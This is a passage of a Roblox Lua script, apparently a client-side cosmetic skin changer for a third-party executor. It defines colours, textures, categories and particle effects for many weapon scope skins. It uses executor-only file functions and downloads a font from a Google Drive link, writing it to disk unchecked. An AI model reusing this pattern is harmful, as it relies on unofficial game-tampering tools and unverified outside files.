	CinnamorollScope = {160, 220, 255},
	KeroppiScope = {100, 220, 100},
	HallowHelloKittyScope = {255, 120, 200},
	FluttershyScope = {255, 220, 130},
	PinkPieScope = {255, 105, 180},
	ShinobuScope = {150, 80, 200},
	KuromiScope = {90, 50, 130},
	ChocoCatScope = {75, 45, 25},
	CatNoirCyanScope = {0, 220, 220},
	TwilightBiScope = {200, 100, 255},
	ChocoScope = {92, 51, 23},
	EasterScope = {255, 255, 255},
	Slimescope = {255, 255, 255},
	ChampulseScope = {185, 14, 28},
	["GOLDCHAMPULSE!SCOPE"] = {255, 215, 0},
	["DIAMONDCHAMPULSE!SCOPE"] = {115, 235, 255},
	["FENIXCHAMPULSE!SCOPE"] = {255, 110, 30},
	["OBISIDIANCHAMPULSE!SCOPE"] = {55, 45, 85},
	["QUARTZAMETHYSTCHAMPULSE!SCOPE"] = {185, 115, 255},
	["BRONZECHAMPULSE!SCOPE"] = {205, 127, 50},
	["SILVERCHAMPULSE!SCOPE"] = {215, 225, 235},
	GreenAppleBowScope = {140, 220, 60},
	AppleStrawberryKittyScope = {255, 80, 120},
	BlueCookieCremeScope = {100, 170, 255},
	PinkMintScope = {255, 160, 200},
	FiliaScope = {150, 60, 200},
	NapolitanScope = {255, 140, 170},
	AppleJackScope = {240, 150, 60},
	SummerAquaScope = {80, 220, 220},
	SweetPetalAppleBlossomScope = {255, 180, 210},
	ChocoFlakeCreamScope = {180, 130, 90},
	RedVelvetScope = {200, 30, 60},
	SwagMusicScope = {150, 80, 220},
	FallScope = {230, 130, 60},
	PusheenScope = {180, 170, 160},
	PudinScope = {255, 210, 130},
	VectorFlourishScope = {120, 220, 100},
	FrutigerAeroScopeV1 = {80, 180, 220},
	FrutigerAeroScopeV2 = {130, 220, 180},
	MoeKawaiiScope = {255, 160, 200},
	PastelKawaiiScope = {255, 240, 180},
	AnyaScope = {255, 192, 203},
	KwaiiCoquettePastelScope = {255, 200, 220},
	TheThreeElementsScope = {200, 150, 100},
	UfoCoquetteScope = {180, 200, 255},
	UKSwagScope = {200, 50, 50},
	IceScope = {150, 220, 255},
	AlienGoddessScope = {80, 255, 120},
	ChocolatMintScope = {130, 220, 185},
	HallowaGingerScope = {255, 140, 0},
	NapolitanGingerScope = {255, 180, 190},
	SwagMuisicGingerScope = {150, 80, 220},
	AngelCoreGingerScope = {255, 240, 200},
	CandyDreamGingerScope = {255, 180, 220},
	HatsuneMikuScope = {0, 255, 255},
	WitchGingerScope = {138, 43, 226},
	ChristmasScope = {50, 210, 90},
	GingerChristmasScope = {50, 210, 90},
	BadtzMaruGingerScope = {35, 35, 45},
	MyMelodyGingerScope = {255, 150, 200},
	ChocoCatGingerScope = {75, 45, 25},
	PochaccoGingerScope = {255, 255, 255},
	CinnamorollGingerScope = {160, 220, 255},
	KeroppiGingerScope = {100, 220, 100},
	KuromiGingerScope = {90, 50, 130},
	PomPomPurinGingerScope = {255, 200, 120},
	HangyodonScope = {0, 128, 128},
	RarityScope = {128, 0, 128},
	TwinLittleStarsScope = {255, 105, 180},
	TuxedoSamScope = {0, 0, 255},
	TuxedoSamScopeV2 = {0, 0, 150},
	UnicornPusheenScope = {255, 182, 193},
	KaseneTetoScope = {255, 0, 0},
	PochaccoScope = {255, 255, 255},
	ChikawaScope = {255, 182, 193},
	PinkyDreamyScop = {255, 192, 203},
	PinkPearlScope = {255, 228, 225},
	MagmaLavaScope = {255, 69, 0},
	SeaScope = {0, 105, 148},
	BratzMaruScope = {255, 215, 0},
	JackScope = {20, 20, 20},
	CoralineScope = {255, 215, 0},
	LightScope = {255, 230, 0},
	["Damel's Scope"] = {220, 30, 50},
	OblivionScope = {255, 85, 0},
	VoidScope = {255, 255, 255},
	Frostbite = {179, 255, 255},
	PinkHarv = {255, 182, 193},
	SteamPunkHarv = {139, 69, 19},
	SteamPunkScope = {139, 69, 19},
	BunnyScope = {255, 192, 203},
	CrimsonScope = {224, 25, 57},
	CreatorScope = {255, 180, 60},
	RedPawScope = {220, 45, 65},
	BluePawscope = {45, 115, 230},
	RainbowPawScope = {255, 100, 200},
	MuiscSwagPawScope = {255, 140, 190},
	ChristmasPawScope = {220, 45, 65},
	HelloKittyPawScope = {255, 105, 150},
	Lovescope = {255, 105, 180},
	Skibidiscope = {255, 170, 0},

	-- KITTY SCOPE
	CutiePurpleKittyScope = {190, 130, 245},
	ChromeKittyScope = {190, 195, 205},
	RainbowKittyScope = {255, 120, 200},
	CutieRedKittyScope = {235, 65, 90},
	CutieGreenKittyScope = {170, 230, 175},
	CutieTealKittyScope = {75, 205, 195},
	CutieYellowKittyScope = {255, 225, 135},
	StarlightGlimmerKittyScope = {190, 150, 240}
}

local EFFECT_COLORS = {}
for name, color in pairs(RGB) do
	EFFECT_COLORS[name] = Color3.fromRGB(color[1], color[2], color[3])
end

--========================================================
-- BEAM & ORIGINAL TRAIL COLORS
--========================================================

local VIBRANT_YELLOW_ORANGE_BEAM = ColorSequence.new({
	ColorSequenceKeypoint.new(0.00, Color3.fromRGB(255, 85, 0)),
	ColorSequenceKeypoint.new(1.00, Color3.fromRGB(255, 85, 0))
})

local VOID_BEAM_COLOR = ColorSequence.new({
	ColorSequenceKeypoint.new(0.00, Color3.fromRGB(255, 255, 255)),
	ColorSequenceKeypoint.new(1.00, Color3.fromRGB(255, 255, 255))
})

local VOID_SCOPE_BEAM_CONFIG = {
	Name = "CustomBeam",
	TextureMode = Enum.TextureMode.Stretch,
	TextureLength = 1.00,
	TextureSpeed = 1.00,
	Width0 = 0.20,
	Width1 = 0.20,
	CurveSize0 = 0.00,
	CurveSize1 = 0.00,
	Segments = 10,
	FaceCamera = false,
	LightEmission = 0.50,
	LightInfluence = 0.00,
	Enabled = true,
	Color = VOID_BEAM_COLOR,
	Transparency = NumberSequence.new({
		NumberSequenceKeypoint.new(0.00, 0.00),
		NumberSequenceKeypoint.new(1.00, 0.00)
	})
}

local CHAMPULSE_RED_BEAM = ColorSequence.new({
	ColorSequenceKeypoint.new(0.00, Color3.fromRGB(225, 22, 42)),
	ColorSequenceKeypoint.new(0.50, Color3.fromRGB(185, 14, 28)),
	ColorSequenceKeypoint.new(1.00, Color3.fromRGB(230, 26, 46))
})

local CHAIN_PULSE_BEAM_SEQUENCES = {
	ChampulseScope = CHAMPULSE_RED_BEAM,
	["GOLDCHAMPULSE!SCOPE"] = ColorSequence.new({
		ColorSequenceKeypoint.new(0.00, Color3.fromRGB(255, 235, 110)),
		ColorSequenceKeypoint.new(0.50, Color3.fromRGB(255, 195, 25)),
		ColorSequenceKeypoint.new(1.00, Color3.fromRGB(215, 150, 0))
	}),
	["DIAMONDCHAMPULSE!SCOPE"] = ColorSequence.new({
		ColorSequenceKeypoint.new(0.00, Color3.fromRGB(115, 235, 255)),
		ColorSequenceKeypoint.new(0.50, Color3.fromRGB(64, 224, 208)),
		ColorSequenceKeypoint.new(1.00, Color3.fromRGB(220, 252, 255))
	}),
	["FENIXCHAMPULSE!SCOPE"] = ColorSequence.new({
		ColorSequenceKeypoint.new(0.00, Color3.fromRGB(255, 195, 50)),
		ColorSequenceKeypoint.new(0.50, Color3.fromRGB(255, 95, 20)),
		ColorSequenceKeypoint.new(1.00, Color3.fromRGB(220, 25, 35))
	}),
	["OBISIDIANCHAMPULSE!SCOPE"] = ColorSequence.new({
		ColorSequenceKeypoint.new(0.00, Color3.fromRGB(65, 50, 95)),
		ColorSequenceKeypoint.new(0.50, Color3.fromRGB(130, 75, 220)),
		ColorSequenceKeypoint.new(1.00, Color3.fromRGB(40, 35, 65))
	}),
	["QUARTZAMETHYSTCHAMPULSE!SCOPE"] = ColorSequence.new({
		ColorSequenceKeypoint.new(0.00, Color3.fromRGB(235, 180, 255)),
		ColorSequenceKeypoint.new(0.50, Color3.fromRGB(175, 95, 255)),
		ColorSequenceKeypoint.new(1.00, Color3.fromRGB(135, 60, 220))
	}),
	["BRONZECHAMPULSE!SCOPE"] = ColorSequence.new({
		ColorSequenceKeypoint.new(0.00, Color3.fromRGB(235, 165, 95)),
		ColorSequenceKeypoint.new(0.50, Color3.fromRGB(185, 110, 45)),
		ColorSequenceKeypoint.new(1.00, Color3.fromRGB(135, 78, 30))
	}),
	["SILVERCHAMPULSE!SCOPE"] = ColorSequence.new({
		ColorSequenceKeypoint.new(0.00, Color3.fromRGB(245, 250, 255)),
		ColorSequenceKeypoint.new(0.50, Color3.fromRGB(190, 200, 215)),
		ColorSequenceKeypoint.new(1.00, Color3.fromRGB(145, 158, 175))
	})
}

local function getChainPulseBeamSequence(styleName)
	return CHAIN_PULSE_BEAM_SEQUENCES[styleName] or CHAMPULSE_RED_BEAM
end

local ORIGINAL_TRAIL_COLOR = ColorSequence.new({
	ColorSequenceKeypoint.new(0.00, Color3.fromRGB(255, 85, 0)),
	ColorSequenceKeypoint.new(1.00, Color3.fromRGB(255, 85, 0))
})

local MMS_BEAM_COLORS = {
	Lovescope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 105, 180)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 105, 180))
	}),
	Skibidiscope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 170, 0)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 170, 0))
	})
}

local PAW_BEAM_COLORS = {
	RainbowPawScope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 0, 0)),
		ColorSequenceKeypoint.new(0.17, Color3.fromRGB(255, 130, 0)),
		ColorSequenceKeypoint.new(0.33, Color3.fromRGB(255, 255, 0)),
		ColorSequenceKeypoint.new(0.50, Color3.fromRGB(0, 220, 70)),
		ColorSequenceKeypoint.new(0.67, Color3.fromRGB(0, 120, 255)),
		ColorSequenceKeypoint.new(0.83, Color3.fromRGB(150, 0, 255)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 0, 100))
	}),
	MuiscSwagPawScope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 105, 180)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(65, 210, 190)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 105, 180))
	}),
	ChristmasPawScope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(220, 25, 45)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(25, 160, 65)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(220, 25, 45))
	}),
	HelloKittyPawScope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(230, 25, 55)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 160, 190)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(230, 25, 55))
	})
}

local KITTY_BEAM_COLORS = {
	CutiePurpleKittyScope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(190, 130, 245)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(190, 130, 245))
	}),
	ChromeKittyScope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(120, 125, 135)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(235, 238, 245)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(145, 150, 160))
	}),
	RainbowKittyScope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 0, 0)),
		ColorSequenceKeypoint.new(0.17, Color3.fromRGB(255, 130, 0)),
		ColorSequenceKeypoint.new(0.33, Color3.fromRGB(255, 255, 0)),
		ColorSequenceKeypoint.new(0.50, Color3.fromRGB(0, 220, 70)),
		ColorSequenceKeypoint.new(0.67, Color3.fromRGB(0, 120, 255)),
		ColorSequenceKeypoint.new(0.83, Color3.fromRGB(150, 0, 255)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 0, 100))
	}),
	CutieRedKittyScope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(235, 65, 90)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(235, 65, 90))
	}),
	CutieGreenKittyScope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(170, 230, 175)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(170, 230, 175))
	}),
	CutieTealKittyScope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(75, 205, 195)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(75, 205, 195))
	}),
	CutieYellowKittyScope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 225, 135)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 225, 135))
	}),
	StarlightGlimmerKittyScope = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(190, 150, 240)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(150, 225, 235)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(190, 150, 240))
	})
}

--========================================================
-- TEXTURES
--========================================================

local TEXTURES = {
	RedScope = "84961185975751",
	BlueScope = "82435090032680",
	Purple = "88934686234709",
	RainbowScope = "127860084045111",
	GoldScope = "97949364982596",
	Rosescope = "102809990017058",
	WhiteScope = "87412774611144",
	WhiteScope2 = "72855494812542",
	BrownScope = "121571274763383",
	GreenScope = "73494069224278",
	TealScope = "115022216481377",
	HalloweenScope = "109286691412951",
	GalaxyScope = "111417502453826",
	AlienScope = "85523519010669",
	ValentineScope = "79823554308428",
	ChromaVectorFlourishScope = "73576049298292",
	PawScope = "81240175267373",
	CyberScope = "113889109679986",
	HappyNewYearScope = "122086913803559",
	LadyNoir = "113455213965513",
	RainbowDashScope = "85978013893097",
	PomPomPurinScope = "93448426421627",
	MyMelodyScope = "83689518548676",
	CinnamorollScope = "109331272063130",
	KeroppiScope = "85447365601859",
	HallowHelloKittyScope = "87175911202111",
	FluttershyScope = "138078031195826",
	PinkPieScope = "81233140778268",
	ShinobuScope = "129716772920139",
	KuromiScope = "139867139703027",
	ChocoCatScope = "92566809803349",
	CatNoirCyanScope = "131180982037558",
	TwilightBiScope = "108862731291876",
	CreatorScope = "119439781607263",
	ChocoScope = "116961984812398",
	EasterScope = "76963856912602",
	Slimescope = "126830596492618",
	ChampulseScope = "73976563422877",
	["GOLDCHAMPULSE!SCOPE"] = "87379314418977",
	["DIAMONDCHAMPULSE!SCOPE"] = "86949484266607",
	["FENIXCHAMPULSE!SCOPE"] = "105187724899556",
	["OBISIDIANCHAMPULSE!SCOPE"] = "76625523748415",
	["QUARTZAMETHYSTCHAMPULSE!SCOPE"] = "137364034624975",
	["BRONZECHAMPULSE!SCOPE"] = "87799595929771",
	["SILVERCHAMPULSE!SCOPE"] = "120652967087741",
	GreenAppleBowScope = "82764504607954",
	AppleStrawberryKittyScope = "119568146178980",
	BlueCookieCremeScope = "133388239485972",
	PinkMintScope = "71532164725857",
	FiliaScope = "70932940623767",
	NapolitanScope = "79744127665364",
	AppleJackScope = "76362909492405",
	SummerAquaScope = "99078829240858",
	SweetPetalAppleBlossomScope = "121702965361666",
	ChocoFlakeCreamScope = "85987967443318",
	RedVelvetScope = "91979423609344",
	SwagMusicScope = "134828538631475",
	FallScope = "118826135119487",
	PusheenScope = "76905425230972",
	PudinScope = "107816958013843",
	VectorFlourishScope = "89091163185390",
	FrutigerAeroScopeV1 = "109961326765377",
	FrutigerAeroScopeV2 = "89548347687314",
	MoeKawaiiScope = "131107656713089",
	PastelKawaiiScope = "121510582236866",
	AnyaScope = "134446987735310",
	KwaiiCoquettePastelScope = "126388750944722",
	TheThreeElementsScope = "122254936124815",
	UfoCoquetteScope = "137323071263645",
	UKSwagScope = "132254542440649",
	IceScope = "97699953297734",
	AlienGoddessScope = "117970027895417",
	ChocolatMintScope = "73232663886600",
	HallowaGingerScope = "77427712462429",
	NapolitanGingerScope = "89287323611069",
	SwagMuisicGingerScope = "108107348961526",
	AngelCoreGingerScope = "75642761780571",
	CandyDreamGingerScope = "117167455554900",
	HatsuneMikuScope = "95638676600780",
	WitchGingerScope = "103864411814140",
	ChristmasScope = "103192362689540",
	GingerChristmasScope = "79019934893800",
	BadtzMaruGingerScope = "80317611938430",
	MyMelodyGingerScope = "79360023314692",
	ChocoCatGingerScope = "82838062193553",
	PochaccoGingerScope = "98580628942308",
	CinnamorollGingerScope = "114627800572034",
	KeroppiGingerScope = "138541605404078",
	KuromiGingerScope = "77098267975563",
	PomPomPurinGingerScope = "123566195321443",
	HangyodonScope = "100419732080878",
	RarityScope = "72734501463043",
	TwinLittleStarsScope = "109758470676326",
	TuxedoSamScope = "134883881635938",
	TuxedoSamScopeV2 = "132240907784536",
	UnicornPusheenScope = "89775394386252",
	KaseneTetoScope = "88755199665171",
	PochaccoScope = "114593408449172",
	ChikawaScope = "133324869312159",
	PinkyDreamyScop = "88129979576126",
	PinkPearlScope = "134754486921928",
	MagmaLavaScope = "106272995546904",
	SeaScope = "119457063803478",
	BratzMaruScope = "140494991420082",
	JackScope = "102992125427386",
	CoralineScope = "109917364975467",
	LightScope = "90098666044011",
	["Damel's Scope"] = "81146047825758",
	OblivionScope = "135381480398132",
	VoidScope = "125806303939871",
	Frostbite = "16039496957",
	PinkHarv = "92066930820665",
	SteamPunkHarv = "139583988756207",
	SteamPunkScope = "79247693905768",
	BunnyScope = "16734052047",
	CrimsonScope = "17590727852",
	RedPawScope = "100736508669717",
	BluePawscope = "87994570694157",
	RainbowPawScope = "118635860093678",
	MuiscSwagPawScope = "131220238845105",
	ChristmasPawScope = "117209957805847",
	HelloKittyPawScope = "81866057579664",
	Lovescope = "119304152798305",
	Skibidiscope = "102514758046479",

	-- KITTY SCOPE TEXTURES
	CutiePurpleKittyScope = "96775559703362",
	ChromeKittyScope = "97518330240128",
	RainbowKittyScope = "132053450978314",
	CutieRedKittyScope = "91411185277248",
	CutieGreenKittyScope = "140502329536622",
	CutieTealKittyScope = "132053450978314",
	CutieYellowKittyScope = "72894520903413",
	StarlightGlimmerKittyScope = "116066327404978"
}

--========================================================
-- CATEGORIES (5 MAIN TABS + MMS TAB WITH NEW SCOPES)
--========================================================

local MATRIX_ENTRIES = {
	"Purple", "RedScope", "BlueScope", "RainbowScope", "GoldScope",
	"Rosescope", "WhiteScope", "WhiteScope2", "GhostScope",
	"BrownScope", "GreenScope", "TealScope",
	"PomPomPurinScope", "MyMelodyScope", "CinnamorollScope", "KeroppiScope",
	"HallowHelloKittyScope", "KuromiScope", "ChocoCatScope", "PusheenScope",
	"UnicornPusheenScope", "TuxedoSamScope", "TuxedoSamScopeV2",
	"PochaccoScope", "ChikawaScope", "HangyodonScope", "TwinLittleStarsScope",
	"EasterScope", "Slimescope", "FallScope", "ChristmasScope", "HallowaGingerScope",
	"WitchGingerScope", "HalloweenScope", "ValentineScope", "HappyNewYearScope",
	"HatsuneMikuScope", "KaseneTetoScope", "ShinobuScope", "SwagMusicScope",
	"LadyNoir", "RainbowDashScope", "BratzMaruScope", "FluttershyScope",
	"PinkPieScope", "CatNoirCyanScope", "TwilightBiScope", "ChocoScope",
	"GreenAppleBowScope", "AppleStrawberryKittyScope", "BlueCookieCremeScope",
	"PinkMintScope", "FiliaScope", "NapolitanScope", "AppleJackScope",
	"SummerAquaScope", "SweetPetalAppleBlossomScope", "ChocoFlakeCreamScope",
	"RedVelvetScope", "PudinScope", "VectorFlourishScope",
	"FrutigerAeroScopeV1", "FrutigerAeroScopeV2", "MoeKawaiiScope",
	"PastelKawaiiScope", "AnyaScope", "KwaiiCoquettePastelScope",
	"TheThreeElementsScope", "UfoCoquetteScope", "UKSwagScope",
	"IceScope", "AlienGoddessScope", "ChocolatMintScope",
	"PinkyDreamyScop", "PinkPearlScope", "MagmaLavaScope", "SeaScope",
	"JackScope", "CoralineScope", "SteamPunkScope",
	"GalaxyScope", "AlienScope", "ChromaVectorFlourishScope",
	"PawScope", "CyberScope", "VoidScope", "Frostbite"
}

local CATEGORIES = {
	MATRIX = MATRIX_ENTRIES,

	GINGER = {
		"HallowaGingerScope",
		"NapolitanGingerScope",
		"SwagMuisicGingerScope",
		"AngelCoreGingerScope",
		"CandyDreamGingerScope",
		"WitchGingerScope",
		"BunnyScope",
		"CrimsonScope",
		"GingerChristmasScope",
		"BadtzMaruGingerScope",
		"MyMelodyGingerScope",
		"ChocoCatGingerScope",
		"PochaccoGingerScope",
		"CinnamorollGingerScope",
		"KeroppiGingerScope",
		"KuromiGingerScope",
		"PomPomPurinGingerScope"
	},

	HARV = {
		"PinkHarv",
		"SteamPunkHarv"
	},

	PAW = {
		"RedPawScope",
		"BluePawscope",
		"RainbowPawScope",
		"MuiscSwagPawScope",
		"ChristmasPawScope",
		"HelloKittyPawScope"
	},

	KITTY = {
		"CutiePurpleKittyScope",
		"ChromeKittyScope",
		"RainbowKittyScope",
		"CutieRedKittyScope",
		"CutieGreenKittyScope",
		"CutieTealKittyScope",
		"CutieYellowKittyScope",
		"StarlightGlimmerKittyScope"
	},

	MMS = {
		"LightScope",
		"CreatorScope",
		"Damel's Scope",
		"OblivionScope",
		"ChampulseScope",
		"GOLDCHAMPULSE!SCOPE",
		"DIAMONDCHAMPULSE!SCOPE",
		"FENIXCHAMPULSE!SCOPE",
		"OBISIDIANCHAMPULSE!SCOPE",
		"QUARTZAMETHYSTCHAMPULSE!SCOPE",
		"BRONZECHAMPULSE!SCOPE",
		"SILVERCHAMPULSE!SCOPE",
		"Lovescope",
		"Skibidiscope"
	}
}

--========================================================
-- STARBORN FONT
--========================================================

local myfont

pcall(function()
	local FONT = {
		name = "Starborn",
		file = "starborn",
		drive = "1TJ9Scv8d3IV-gST8cBJ5kFfAREoLulfT"
	}

	if not isfile(FONT.file .. ".ttf") then
		writefile(
			FONT.file .. ".ttf",
			game:HttpGet(
				"https://drive.google.com/uc?export=download&id=" .. FONT.drive
			)
		)
	end

	writefile(FONT.file .. ".json", HttpService:JSONEncode({
		name = FONT.name,
		faces = {{
			name = "Regular",
			weight = 400,
			style = "normal",
			assetId = getcustomasset(FONT.file .. ".ttf")
		}}
	}))

	myfont = Font.new(getcustomasset(FONT.file .. ".json"))
end)

--========================================================
-- WEAPON-BOUND LOCAL EFFECTS, DECORATION MODELS, CUTE SHOT BURST, IMPACT EFFECTS & RICOCHET
--========================================================

local originalProperties = setmetatable({}, {__mode = "k"})
local activeCustomEffects = {}
local decorationModelCache = {}
local frostbiteRuntimeConns = {}
local lastShotTriggerClock = 0
local lastEquippedClock = 0
local activeRicochetGeneration = 0
local shotWatcherConn

local function clearFrostbiteRuntime()
	for _, conn in ipairs(frostbiteRuntimeConns) do
		if conn and conn.Connected then
			pcall(function() conn:Disconnect() end)
		end
	end
	table.clear(frostbiteRuntimeConns)
end

local function isDecorationPart(object)
	if not object then return false end
	if object:IsA("Model") and string.find(object.Name, "ScopeCustomDecoration_", 1, true) then
		return true
	end
	if object.Name == "FrostbiteStar64Tip" then
		return true
	end
	local ancestorModel = object:FindFirstAncestorWhichIsA("Model")
	return ancestorModel ~= nil and string.find(ancestorModel.Name, "ScopeCustomDecoration_", 1, true) ~= nil
end

local function clearCustomEffects()
	clearFrostbiteRuntime()
	for _, obj in ipairs(activeCustomEffects) do
		if obj and obj.Parent then
			pcall(function() obj:Destroy() end)
		end
	end
	table.clear(activeCustomEffects)
end

local function clearActiveRicochetFolder()
	local folder = workspace:FindFirstChild("OblivionRicochetFX")
	if folder then
		pcall(function() folder:Destroy() end)
	end
end

local function getScopeEffectPalette(styleName)
	if styleName == "VoidScope" then
		return ColorSequence.new({
			ColorSequenceKeypoint.new(0.00, Color3.fromRGB(220, 150, 255)),
			ColorSequenceKeypoint.new(0.50, Color3.fromRGB(140, 40, 255)),
			ColorSequenceKeypoint.new(1.00, Color3.fromRGB(60, 10, 130))
		}), VOID_BEAM_COLOR
	elseif styleName == "Frostbite" then
		return FROSTBITE_CONFIG.FrostVaporColor, FROSTBITE_BEAM_COLOR
	elseif isChainPulseStyle(styleName) then
		local seq = getChainPulseBeamSequence(styleName)
		return seq, seq
	elseif styleName == "OblivionScope" then
		return OBLIVION_CONFIG.FireColor, OBLIVION_CONFIG.Beam.Color
	else
		return ColorSequence.new({
			ColorSequenceKeypoint.new(0.00, Color3.fromRGB(255, 255, 90)),
			ColorSequenceKeypoint.new(0.45, Color3.fromRGB(255, 140, 30)),
			ColorSequenceKeypoint.new(1.00, Color3.fromRGB(255, 45, 25))
		}), VIBRANT_YELLOW_ORANGE_BEAM
	end
end

local function snowEmitterValid(em)
	return em ~= nil and em.Parent ~= nil
end

local function applyFrostbiteEffectsToPart(part)
	if not part or not part:IsA("BasePart") then return end
	if part.Parent and part.Parent:FindFirstChildOfClass("Humanoid") then return end
	if part:GetAttribute("FrostbiteApplied") then return end
	part:SetAttribute("FrostbiteApplied", true)

	local function getOrCreateAtt(name, pos)
		local existing = part:FindFirstChild(name)
		if existing and existing:IsA("Attachment") then
			return existing
		end
		local att = Instance.new("Attachment")
		att.Name = name
		att.Position = pos
		att.Parent = part
		table.insert(activeCustomEffects, att)
		return att
	end

	local auroraAtt0 = getOrCreateAtt("FrostbiteAuroraAtt0", Vector3.new(0, 0.14, -0.35))
	local auroraAtt1 = getOrCreateAtt("FrostbiteAuroraAtt1", Vector3.new(0, -0.14, 0.35))

	local auroraTrail = Instance.new("Trail")
	auroraTrail.Name = "FrostbiteAuroraWake"
	auroraTrail.Attachment0 = auroraAtt0
	auroraTrail.Attachment1 = auroraAtt1
	auroraTrail.Texture = FROSTBITE_CONFIG.AuroraWakeTexture
	auroraTrail.TextureMode = Enum.TextureMode.Stretch
	auroraTrail.Color = FROSTBITE_CONFIG.AuroraWakeColor
	auroraTrail.LightEmission = 1
	auroraTrail.LightInfluence = 0
	auroraTrail.FaceCamera = true
	auroraTrail.Lifetime = 0.24
	auroraTrail.MinLength = 0.02
	auroraTrail.WidthScale = NumberSequence.new({
		NumberSequenceKeypoint.new(0.00, 1.00),
		NumberSequenceKeypoint.new(1.00, 0.00)
	})
	auroraTrail.Transparency = NumberSequence.new(0.15)
	auroraTrail.Parent = part
	table.insert(activeCustomEffects, auroraTrail)

	local centerAtt = getOrCreateAtt("FrostbiteCenterAtt", Vector3.zero)

	local vaporEmitter = Instance.new("ParticleEmitter")
	vaporEmitter.Name = "FrostbiteFrostVapor"
	vaporEmitter.Texture = FROSTBITE_CONFIG.FrostVaporTexture
	vaporEmitter.Color = FROSTBITE_CONFIG.FrostVaporColor
	vaporEmitter.LightEmission = 1
	vaporEmitter.LightInfluence = 0
	vaporEmitter.LockedToPart = true
	vaporEmitter.Size = NumberSequence.new({
		NumberSequenceKeypoint.new(0.00, 0.35),
		NumberSequenceKeypoint.new(0.50, 0.72),
		NumberSequenceKeypoint.new(1.00, 0.25)
	})
	vaporEmitter.Transparency = NumberSequence.new({
		NumberSequenceKeypoint.new(0.00, 0.15),
		NumberSequenceKeypoint.new(0.50, 0.45),
		NumberSequenceKeypoint.new(1.00, 1.00)
	})
	vaporEmitter.Lifetime = NumberRange.new(0.35, 0.55)
	vaporEmitter.Rate = 18
	vaporEmitter.Speed = NumberRange.new(0.1, 0.5)
	vaporEmitter.SpreadAngle = Vector2.new(360, 360)
	vaporEmitter.RotSpeed = NumberRange.new(-45, 45)
	vaporEmitter.Rotation = NumberRange.new(0, 360)
	vaporEmitter.Parent = centerAtt
	table.insert(activeCustomEffects, vaporEmitter)

	local leftAtt = getOrCreateAtt("FrostbiteSnowLeftAtt", Vector3.new(-part.Size.X * 0.55, 0, 0))
	local rightAtt = getOrCreateAtt("FrostbiteSnowRightAtt", Vector3.new(part.Size.X * 0.55, 0, 0))

	local function createSnowEmitter(sideName, attach, dirVec)
		local snow = Instance.new("ParticleEmitter")
		snow.Name = "FrostbiteSnowCrystals_" .. sideName
		snow.Texture = FROSTBITE_CONFIG.SnowCrystalsTexture
		snow.Color = ColorSequence.new(Color3.fromRGB(225, 248, 255))
		snow.LightEmission = 0.85
		snow.LightInfluence = 0.1
		snow.Size = NumberSequence.new({
			NumberSequenceKeypoint.new(0.00, 0.24),
			NumberSequenceKeypoint.new(0.65, 0.18),
			NumberSequenceKeypoint.new(1.00, 0.00)
		})
		snow.Transparency = NumberSequence.new({
			NumberSequenceKeypoint.new(0.00, 0.05),
			NumberSequenceKeypoint.new(0.55, 0.45),
			NumberSequenceKeypoint.new(1.00, 1.00)
		})
		snow.Lifetime = NumberRange.new(0.28, 0.42)
		snow.Speed = NumberRange.new(2.2, 3.8)
		snow.SpreadAngle = Vector2.new(18, 18)
		snow.EmissionDirection = dirVec
		snow.RotSpeed = NumberRange.new(-90, 90)
		snow.Rotation = NumberRange.new(0, 360)
		snow.Rate = 0
		snow.Parent = attach
		table.insert(activeCustomEffects, snow)
		return snow
	end

	local leftSnow = createSnowEmitter("Left", leftAtt, Enum.NormalId.Left)
	local rightSnow = createSnowEmitter("Right", rightAtt, Enum.NormalId.Right)

	local snowAlive = true
	task.spawn(function()
		while snowAlive and snowEmitterValid(leftSnow) and snowEmitterValid(rightSnow) do
			if customizerEnabled and currentStyle == "Frostbite" then
				pcall(function()
					leftSnow:Emit(FROSTBITE_CONFIG.SnowCrystalsPerSide)
					rightSnow:Emit(FROSTBITE_CONFIG.SnowCrystalsPerSide)
				end)
			end
			task.wait(FROSTBITE_CONFIG.SnowCrystalsEmitInterval)
		end
	end)

	local starPart = Instance.new("Part")
	starPart.Name = "FrostbiteStar64Tip"
	starPart.Size = Vector3.new(0.45, 0.45, 0.04)
	starPart.Transparency = 1
	starPart.Anchored = false
	starPart.CanCollide = false
	starPart.CanQuery = false
	starPart.CanTouch = false
	starPart.Massless = true
	starPart.CFrame = part.CFrame * CFrame.new(0, 0, -(part.Size.Z * 0.5 + 0.35))
	starPart.Parent = part
